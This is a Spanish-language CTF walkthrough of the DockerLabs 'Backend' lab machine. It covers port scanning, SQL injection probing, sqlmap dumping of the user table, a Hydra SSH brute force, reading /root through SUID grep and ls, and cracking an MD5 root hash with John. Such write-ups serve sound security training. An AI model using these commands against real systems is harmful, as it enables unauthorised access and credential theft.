# 🕵️ Writeup — *Backend* (DockerLabs)

## 1) Nmap
```bash
nmap -sS -sV -sc -p- 172.17.0.2
```
**Puertos:**  
- `22/tcp (SSH)`  
- `80/tcp (HTTP)`  

---

## 2) Enumeración web
Accediendo a `http://172.17.0.2/` se muestra la página por defecto con un formulario de **login**.  

Se utiliza Gobuster para verificar directorios:  
```bash
gobuster dir -u http://172.17.0.2 -w /usr/share/wordlists/dirbuster/directory-list-2.3-medium.txt -x php,html,txt
```
**Resultado:** solo está presente `login.html`.

---

## 3) Prueba de inyección SQL
Se introduce:
```
'
```
y la aplicación devuelve error → posible SQLi.

Se prueba:
```
' OR '1'='1
```
Respuesta: *wrong credentials*.

---

## 4) Explotación con SQLMap
Detección de inyección y bases de datos:
```bash
sqlmap --url "http://172.17.0.2/login.html" --forms -dbs --batch
```
**Resultado:** base de datos `users`.

Tablas dentro:
```bash
sqlmap --url "http://172.17.0.2/login.html" --forms -D users --tables --batch
```
**Resultado:** tabla `usuarios`.

Columnas:
```bash
sqlmap --url "http://172.17.0.2/login.html" --forms -D users -T usuarios --columns --batch
```

Volcado de `username` y `password`:
```bash
sqlmap --url "http://172.17.0.2/login.html" --forms   -D users -T usuarios -C password,username   --dump --batch --output-dir .
```

Separar usuarios y contraseñas:
```bash
cut -d "," -f1 ./172.17.0.2/dump/users/usuarios.csv > usuarios.txt
cut -d "," -f2 ./172.17.0.2/dump/users/usuarios.csv > passwords.txt
```

---

## 5) Acceso inicial
Se usan las credenciales con Hydra:
```bash
hydra -L usuarios.txt -P passwords.txt ssh://172.17.0.2
```
**Resultado:** usuario válido → **pepe**.  

Acceso por SSH:
```bash
ssh pepe@172.17.0.2
```

---

## 6) Escalada de privilegios — SUID
Se buscan binarios con SUID:
```bash
find / -perm -4000 2>/dev/null
```
**Resultado:** `grep`, `ls`.

Con `ls` en `/root`:
```bash
ls /root
```
**Resultado:** `pass.hash`

Leer contenido con `grep`:
```bash
grep "" /root/pass.hash
```
**Resultado:**  
```
e43833c4c9d5ac444e16bb94715a75e4
```

---

## 7) Cracking de hash
Identificado como **MD5**. Se rompe con John:
```bash
echo "e43833c4c9d5ac444e16bb94715a75e4" > hash.txt
john --wordlist=/usr/share/wordlists/rockyou.txt hash.txt
```
**Resultado:** contraseña root descubierta.

---

## 8) Acceso root
Con la contraseña obtenida, iniciar sesión como root:
```bash
su root
```

---

## 9) Verificación
```bash
whoami
id
```
**Salida esperada:**
```
root
uid=0(root) gid=0(root) groups=0(root)
```
